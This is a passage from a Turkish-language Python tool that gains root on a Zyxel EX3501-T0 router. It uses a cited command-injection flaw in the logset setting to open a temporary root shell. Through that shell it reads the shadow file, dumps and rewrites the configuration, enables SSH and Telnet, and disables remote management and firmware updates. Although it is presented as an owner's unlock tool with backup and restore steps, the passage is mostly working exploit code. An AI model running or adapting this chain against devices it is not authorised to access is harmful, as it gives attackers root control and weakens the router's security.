                    log("%s Gecici root shell hazir (uid=0, port %d)"
                        % (OK, SHELL_PORT))
                    return
            log("[DURDURULDU] Port acik ama uid=0 dogrulanamadi.")
            sys.exit(1)
        time.sleep(2)
    log("[DURDURULDU] Port %d acilmadi. Web arayuzde 1 hatali giris yapip "
        "tekrar deneyin." % SHELL_PORT)
    sys.exit(1)


def _read_zy_shadow(args):
    """Cihazdaki /data/zy_shadow icerigini gecici shell'den okur."""
    src_ip = detect_local_subnet_ip(args.ip)
    for cmd, out in sh(args.ip, SHELL_PORT, ["cat /data/zy_shadow"], source_ip=src_ip):
        if cmd.startswith("cat"):
            return out.strip()
    return ""


def _write_config_via_shell(args, raw_bytes):
    """Config'i gecici root shell uzerinden b64 ile yukler ve dogrular."""
    src_ip = detect_local_subnet_ip(args.ip)
    b64 = base64.b64encode(raw_bytes).decode()
    want_md5 = hashlib.md5(raw_bytes).hexdigest()

    CH, BATCH = 200, 40
    chunks = [b64[i:i + CH] for i in range(0, len(b64), CH)]
    sh(args.ip, SHELL_PORT, ["rm -f /tmp/cfg.b64 /tmp/zcfg.new"], source_ip=src_ip)
    for bi in range(0, len(chunks), BATCH):
        part = chunks[bi:bi + BATCH]
        cmd = "\n".join("echo '%s' >> /tmp/cfg.b64" % c for c in part)
        sh(args.ip, SHELL_PORT, [cmd], source_ip=src_ip)

    decode = ("openssl base64 -d -in /tmp/cfg.b64 > /tmp/zcfg.new 2>/dev/null; "
              "echo rc=$?; wc -c /tmp/zcfg.new; md5sum /tmp/zcfg.new")
    out = ""
    for cmd, o in sh(args.ip, SHELL_PORT, [decode], source_ip=src_ip):
        out += o
    if want_md5 not in out:
        sys.exit("%s config yukleme md5 uyusmadi:\n%s" % (FAIL, out[-400:]))
    log("%s Config /tmp/zcfg.new olarak yuklendi (md5 dogru)" % OK)


def do_setup(args):
    """Etkilesimli sihirbaz: adim adim sorular sorar, sonra do_root'u cagirir."""
    print("\n============================================================")
    print("  Zyxel EX3501-T0 Root Sihirbazi")
    print("============================================================\n")

    # Adim 1: Baglanti bilgileri
    print("[1/4] Baglanti bilgileri")
    ip = _ask("  Modem IP adresi", args.ip or DEFAULT_IP)
    admin_user = _ask("  Admin kullanici adi", args.admin_user or DEFAULT_ADMIN_USER)
    admin_pass = args.admin_pass or get_password(
        "  Admin sifresi (web arayuz): ", hidden=True)

    # Adim 2: Root sifresi
    print("\n[2/4] Root sifresi")
    root_pw = args.root_pass or get_password(
        "  Yeni root sifresi (bos -> rastgele uretilir): ", hidden=True)

    # Adim 3: Secenekler
    print("\n[3/4] Secenekler (E/h)")
    enable_ssh = _ask_yesno("  SSH & Telnet erisimini ac (22/23)?", True)
    disable_tr069 = _ask_yesno("  Uzaktan yonetimi kapat (TR-069)?", True)
    disable_updates = _ask_yesno("  Otomatik firmware guncellemesini kapat?", True)

    args.ip = ip
    args.admin_user = admin_user
    args.admin_pass = admin_pass
    args.root_pass = root_pw
    args.opts = {
        "enable_ssh_telnet": enable_ssh,
        "disable_tr069": disable_tr069,
        "disable_updates": disable_updates,
    }

    print("\n------------------------------------------------------------")
    print("Ozet:")
    print("  Modem     : http://%s  (admin: %s)" % (ip, admin_user))
    print("  Root sifre: %s" % ("*" * max(len(root_pw or ""), 1)))
    print("  SSH/Telnet: %s" % ("ACIK" if enable_ssh else "kapali"))
    print("  TR-069    : %s" % ("kapatilacak" if disable_tr069 else "acik kalacak"))
    print("  Guncelleme: %s" % ("kapatilacak" if disable_updates else "acik kalacak"))
    print("------------------------------------------------------------")
    if not _ask_yesno("Devam edilsin mi?", True):
        print("Iptal edildi.")
        return 0

    # Adim 4: Islem
    print("\n[4/4] Islem basliyor...\n")
    do_root(args)
    return 0


def _ask(prompt, default):
    try:
        s = input("%s [%s]: " % (prompt, default)).strip()
    except EOFError:
        # stdin kapali (ornegin cift tiklamayla terminal olmadan acilmis).
        # Varsayilan degerle devam et.
        print()
        return default
    return s or default


def _ask_yesno(prompt, default=True):
    try:
        s = input("%s [%s]: " % (prompt, "E" if default else "h")).strip().lower()
    except EOFError:
        print()
        return default
    if not s:
        return default
    return s in ("e", "evet", "y", "yes", "true", "1")


def do_root(args):
    if not HAVE_CRYPTO:
        sys.exit("pycryptodome gerekli: pip install requests pycryptodome")

    ip = args.ip or DEFAULT_IP
    admin_user = args.admin_user or DEFAULT_ADMIN_USER
    admin_pass = args.admin_pass or get_password(
        "Admin sifresi (%s@%s): " % (admin_user, ip), hidden=True)
    root_pw = args.root_pass or get_password(
        "Yeni root sifresi (bos -> rastgele): ", hidden=True)
    if not root_pw:
        root_pw = "".join(random.choice("abcdefghijklmnopqrstuvwxyz"
                                        "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789")
                          for _ in range(16))
        print("%s Uretilen root sifresi: %s" % (INFO, root_pw))
    if len(root_pw) < 6:
        sys.exit("Root sifresi en az 6 karakter olmali.")

    opts = getattr(args, "opts", None) or {}

    log("\nHedef: http://%s  (admin: %s)" % (ip, admin_user))
    log("Root sifresi: %s" % ("*" * len(root_pw)))

    # 0) Orijinal config yedegi (web, root shell olmadan, islem oncesi)
    try:
        z_pre = Zyxel(ip, admin_user, admin_pass, timeout=args.timeout)
        z_pre.login()
        web_bak = z_pre.web_backup_config()
        stamp0 = time.strftime("%Y%m%d-%H%M%S")
        web_bak_path = os.path.join(WORK, "zcfg_config.orig-%s.json" % stamp0)
        os.makedirs(WORK, exist_ok=True)
        with open(web_bak_path, "w", encoding="utf-8") as fh:
            json.dump(web_bak, fh)
        log("%s Orijinal yedek (web, sifreli): %s" % (OK, web_bak_path))
    except Exception as e:
        log("%s Web yedegi alinamadi (devam ediliyor): %s" % (WARN, e))

    # 1) Gecici root shell
    log("\n[1/5] Gecici root shell (CVE-2026-6952)...")
    _inject_root_shell(args)

    # 2) Mevcut sifreyi ogrenmeyi dene
    src_ip = detect_local_subnet_ip(ip)
    zy_shadow = _read_zy_shadow(args)
    learned = False
    if zy_shadow and shadow_matches(zy_shadow, root_pw):
        log("%s Mevcut root sifresi zaten secilen sifreyle uyusuyor."
            % OK)
        learned = True

    # 3) Config indir + yedekle
    log("\n[2/5] Config indiriliyor + yedekleniyor...")
    os.makedirs(WORK, exist_ok=True)
    raw = None
    for cmd, out in sh(args.ip, SHELL_PORT,
                       ["openssl base64 -in %s 2>/dev/null" % CONFIG_PATH],
                       source_ip=src_ip):
        if cmd.startswith("openssl"):
            b64 = "".join(out.split())
            b64 += "=" * ((4 - len(b64) % 4) % 4)
            raw = base64.b64decode(b64)
    if raw is None:
        sys.exit("%s config okunamadi." % FAIL)
    stamp = time.strftime("%Y%m%d-%H%M%S")
    local_bak = os.path.join(WORK, "zcfg_config.backup-%s.json" % stamp)
    with open(local_bak, "wb") as f:
        f.write(raw)
    log("%s Yedek (yerel): %s (%d byte)" % (OK, local_bak, len(raw)))
    # cihaza da yedek
    sh(args.ip, SHELL_PORT,
       ["cp %s /data/zcfg_config.backup-%s.json && sync" % (CONFIG_PATH, stamp)],
       source_ip=src_ip)
    log("%s Yedek (cihaz): /data/zcfg_config.backup-%s.json" % (OK, stamp))

    j = json.loads(raw.decode("utf-8", errors="replace"))

    # 4) Yama
    need_reboot = True
    if config_ok(j, root_pw, opts):
        log("\n[3/5] Config zaten istenen durumda; reboot atlanacak.")
        need_reboot = False
    else:
        log("\n[3/5] Config yamalaniyor...")
        diffs = edit_config(j, root_pw, opts)
        for d in diffs:
            log("  * %s" % d)
        new_raw = zcmd_dumps(j).encode("utf-8")
        _write_config_via_shell(args, new_raw)

        # 5) zcmd durdur + yaz + reboot
        log("\n[4/5] Config yaziliyor + reboot...")
        cmds = [
            "kill -9 $(pidof zcmd) 2>/dev/null; sleep 1",
            "cp /tmp/zcfg.new %s.tmp && chmod 644 %s.tmp && "
            "chown 21:21 %s.tmp && mv %s.tmp %s && sync" %
            (CONFIG_PATH, CONFIG_PATH, CONFIG_PATH, CONFIG_PATH, CONFIG_PATH),
            "md5sum %s; wc -c %s" % (CONFIG_PATH, CONFIG_PATH),
        ]
        sh(args.ip, SHELL_PORT, cmds, source_ip=src_ip)
        # reboot (baglanti kopar)
        try:
            sock = socket.create_connection((ip, SHELL_PORT), timeout=5)
            sock.sendall(b"sync; reboot\n")
            time.sleep(1)
            sock.close()
        except OSError:
            pass
        log("%s Reboot komutu gonderildi." % INFO)
        log("%s Router geri gelene kadar bekleniyor (login sayfasi hazir olana kadar)..." % INFO)
        if not wait_web_ready(ip, 420):
            sys.exit("%s web arayuzu (login sayfasi) hazir olmadi." % FAIL)
        log("%s Web arayuzu hazir (login sayfasi yuklendi)." % OK)
        time.sleep(5)

    # 6) Sifre degistirme: dalcmd ile hem web hem SSH guncellenir
    #    (reboot sonrasi root web sifresi admin sifresine esitlenmisti)
    src_ip = detect_local_subnet_ip(ip)
    try:
        wz_check = Zyxel(ip, "root", root_pw, timeout=args.timeout)
        wz_check.login()
        log("%s Root sifresi zaten dogru; degisiklik gerekmiyor." % OK)
    except Exception:
        log("%s Sifre degisimi icin gecici root shell yeniden aciliyor..." % INFO)
        _inject_root_shell(args)
        src_ip = detect_local_subnet_ip(ip)
        ok, msg = change_root_password_via_dalcmd(ip, admin_pass, root_pw,
                                                  source_ip=src_ip)
        if not ok:
            sys.exit("%s Sifre degistirilemedi: %s" % (FAIL, msg))
        log("%s Root sifresi degistirildi (web + SSH)." % OK)

    # 7) Dogrula
    log("\n[5/5] Dogrulama...")
    # Web root login testi
    web_root_ok = False
    try:
        wz = Zyxel(ip, "root", root_pw, timeout=args.timeout)
        wz.login()
        web_root_ok = True
        log("%s WEB root giris: BASARILI (root/%s)" % (OK, root_pw))
    except Exception as e:
        log("%s WEB root giris basarisiz: %s" % (WARN, e))

    # SSH testi
    ssh_ok = False
    ssh_port_open = port_open(ip, SSH_PORT)
    if not ssh_port_open:
        log("%s SSH testi: port 22 kapali" % INFO)
    elif not HAVE_PARAMIKO:
        log("%s SSH testi atlandi: paramiko kurulu degil (port 22 acik)" % WARN)
    else:
        try:
            c = paramiko.SSHClient()
            c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            c.connect(ip, SSH_PORT, username="root", password=root_pw,
                      timeout=15, allow_agent=False, look_for_keys=False)
            ch = c.invoke_shell(term="vt100", width=80, height=24)
            time.sleep(0.8)
            if ch.recv_ready():
                ch.recv(8192)
            ch.send(b"id\n")
            time.sleep(1.0)
            buf = b""
            t0 = time.time()
            while time.time() - t0 < 4:
                if ch.recv_ready():
                    buf += ch.recv(8192)
                    if b"uid=" in buf:
                        break
                time.sleep(0.2)
            c.close()
            ssh_ok = "uid=0" in buf.decode(errors="replace")
        except Exception as e:
            log("%s SSH testi: %s" % (WARN, e))
        if ssh_ok:
            log("%s SSH (22) root giris: BASARILI" % OK)
        else:
            log("%s SSH testi: giris basarisiz" % WARN)

    # Telnet testi
    telnet_ok = False
    telnet_port_open = port_open(ip, TELNET_PORT)
    if telnet_port_open:
        try:
            s = socket.create_connection((ip, TELNET_PORT), timeout=8)
            s.settimeout(0.5)
            time.sleep(1)
            try:
                s.recv(4096)
            except OSError:
                pass
            s.sendall(b"root\r\n")
            time.sleep(0.6)
            try:
                s.recv(4096)
            except OSError:
                pass
            s.sendall(root_pw.encode() + b"\r\n")
            time.sleep(0.8)
            try:
                s.recv(4096)
            except OSError:
                pass
            s.sendall(b"id\r\n")
            buf = b""
            t0 = time.time()
            while time.time() - t0 < 3:
                try:
                    chunk = s.recv(4096)
                    if not chunk:
                        break
                    buf += chunk
                    if b"uid=0" in buf:
                        break
                except socket.timeout:
                    pass
            s.close()
            telnet_ok = b"uid=0" in buf
        except OSError:
            pass
    if telnet_ok:
        log("%s Telnet (23) root giris: BASARILI" % OK)

    # 7) Temizlik
    log("\nTemizlik: logset enjeksiyonu geri aliniyor...")
    _restore_logset(args)
    # /data/x sil (reboot zaten siler ama emin olalim)
    if port_open(ip, SHELL_PORT, source_ip=src_ip):
        sh(ip, SHELL_PORT, ["rm -f %s" % WRAPPER_PATH], source_ip=src_ip)

    # Sonuc
    print("\n" + "=" * 60)
    print("TAMAMLANDI" if (web_root_ok or ssh_ok or telnet_ok) else "TAMAMLANAMADI")
    print("=" * 60)
    if web_root_ok:
        print("  Web arayuz: http://%s  -> kullanici: root, sifre: %s" % (ip, root_pw))
    else:
        print("  Web root  : BASARISIZ (HTTP yetkisi verilmemis olabilir)")
    if ssh_ok:
        print("  SSH       : ssh root@%s  (sifre: %s)" % (ip, root_pw))
    elif ssh_port_open and not HAVE_PARAMIKO:
        print("  SSH       : port 22 acik, dogrulanamadi (paramiko yok)")
    elif ssh_port_open:
        print("  SSH       : port 22 acik, root girisi basarisiz")
    else:
        print("  SSH       : port 22 kapali")
    if telnet_ok:
        print("  Telnet    : telnet %s  (root / %s)" % (ip, root_pw))
    else:
        print("  Telnet    : dogrulanamadi (%s)" %
              ("port 23 acik, giris basarisiz" if telnet_port_open else "port 23 kapali"))
    print("  Yedek     : %s" % local_bak)
    if learned:
        print("  NOT       : Sifre degismedi (zaten %s idi)" % root_pw)
    return 0 if (web_root_ok or ssh_ok or telnet_ok) else 1


def _restore_logset(args):
    path = backup_path(args)
    if not os.path.exists(path):
        log("%s logset yedegi yok (%s); atlaniyor." % (WARN, path))
        return
    with open(path, encoding="utf-8") as fh:
        orig = json.load(fh)
    try:
        z = Zyxel(args.ip, args.admin_user, args.admin_pass, timeout=args.timeout)
        z.login()
        z.put_dal("logset", orig)
        log("%s logset orijinal haline donduruldu." % OK)
    except Exception as e:
        log("%s logset geri alinamadi: %s" % (WARN, e))


def do_restore(args):
    if not HAVE_CRYPTO:
        sys.exit("pycryptodome gerekli: pip install requests pycryptodome")
    _restore_logset(args)
    src_ip = detect_local_subnet_ip(args.ip)
    if port_open(args.ip, SHELL_PORT, source_ip=src_ip):
        sh(args.ip, SHELL_PORT, ["rm -f %s" % WRAPPER_PATH], source_ip=src_ip)
        log("%s wrapper silindi." % OK)
    log("%s Enjeksiyon geri alindi. (Config yamasi ayri tutulur; "
        "geri almak icin yedek config'i geri yukleyin.)" % INFO)
    return 0


# ==========================================================================
# CLI
# ==========================================================================
def build_parser():
    p = argparse.ArgumentParser(
        description="Zyxel EX3501-T0 root erisim araci",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""Ornek:
  python ex3501_root.py status --admin-pass "ADMIN_SIFRENIZ"
  python ex3501_root.py root --admin-pass "ADMIN_SIFRENIZ" --root-pass "YENI_ROOT_SIFRENIZ"
  python ex3501_root.py restore --admin-pass "ADMIN_SIFRENIZ"
""")
    p.add_argument("--ip", default=os.environ.get("EX3501_IP", DEFAULT_IP),
                   help="router adresi (varsayilan 192.168.1.1)")
    p.add_argument("--admin-user", default=os.environ.get("EX3501_ADMIN_USER", DEFAULT_ADMIN_USER),
                   help="web admin kullanicisi (varsayilan admin)")
    p.add_argument("--admin-pass", default=os.environ.get("EX3501_ADMIN_PASS"),
                   help="web admin sifresi")
    p.add_argument("--root-pass", default=os.environ.get("EX3501_ROOT_PASS"),
                   help="root sifresi (bos -> rastgele uretilir)")
    p.add_argument("--backup", help="logset yedek dosyasi (varsayilan work/logset_orig.json)")
    p.add_argument("--timeout", type=float, default=15.0)

    sub = p.add_subparsers(dest="action")
    # Her subcommand de ayni argumanlari kabul etsin (status --ip ... gibi)
    for name, hlp in (("setup", "etkilesimli sihirbaz (adim adim sorular)"),
                      ("status", "durumu gor (salt-okunur)"),
                      ("root", "root sifresini ogren/degistir + erisimi ac"),
                      ("restore", "logset enjeksiyonunu geri al")):
        sp = sub.add_parser(name, help=hlp)
        sp.add_argument("--ip", default=argparse.SUPPRESS,
                        help="router adresi")
        sp.add_argument("--admin-user", default=argparse.SUPPRESS,
                        help="web admin kullanicisi")
        sp.add_argument("--admin-pass", default=argparse.SUPPRESS,
                        help="web admin sifresi")
        sp.add_argument("--root-pass", default=argparse.SUPPRESS,
                        help="root sifresi")
        sp.add_argument("--backup", default=argparse.SUPPRESS,
                        help="logset yedek dosyasi")
        sp.add_argument("--timeout", type=float, default=argparse.SUPPRESS)
    return p


def _merge_args(p, args):
    """Subcommand icindeki SUPPRESS'li argumanlari global/default ile birlestirir."""
    defaults = {
        "ip": os.environ.get("EX3501_IP", DEFAULT_IP),
        "admin_user": os.environ.get("EX3501_ADMIN_USER", DEFAULT_ADMIN_USER),
        "admin_pass": os.environ.get("EX3501_ADMIN_PASS"),
        "root_pass": os.environ.get("EX3501_ROOT_PASS"),
        "backup": None,
        "timeout": 15.0,
    }
    for k, d in defaults.items():
        if not hasattr(args, k):
            setattr(args, k, d)
    return args


def main():
    args = build_parser().parse_args()
    # Arguman verilmeden calistirilirsa -> etkilesimli sihirbaz baslat
    if not args.action:
        args = _merge_args(build_parser(), args)
        return do_setup(args)
    args = _merge_args(build_parser(), args)
    try:
        return {
            "setup": do_setup,
            "status": do_status,
            "root": do_root,
            "restore": do_restore,
        }[args.action](args)
    except AuthError as e:
        sys.exit("%s %s" % (FAIL, e))
    except requests.exceptions.RequestException as e:
        sys.exit("%s web baglantisi kurulamadi (%s): %s" % (FAIL, args.ip, e))
    except OSError as e:
        sys.exit("%s baglanti hatasi: %s" % (FAIL, e))
    except (RuntimeError, ValueError) as e:
        sys.exit("%s %s" % (FAIL, e))


if __name__ == "__main__":
    sys.exit(main())
